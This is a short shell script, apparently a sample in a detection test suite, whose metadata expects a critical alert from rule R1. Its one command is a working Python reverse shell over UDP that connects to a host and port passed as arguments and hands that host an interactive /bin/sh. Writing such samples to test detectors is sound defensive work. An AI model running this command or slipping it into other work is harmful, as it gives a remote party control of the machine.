#!/bin/sh
# @file python-udp.sh
# @brief Python connects a UDP socket, announces itself and becomes sh on it.
# @author Santiago Caicedo
#
# source: revshells.com, Python3 #2, with a datagram socket
# mode: reverse-udp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import socket,os,sys;s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);s.connect((sys.argv[1],int(sys.argv[2])));s.send(b"ready\n");[os.dup2(s.fileno(),fd) for fd in (0,1,2)];os.execl("/bin/sh","sh","-i")' "$1" "$2"
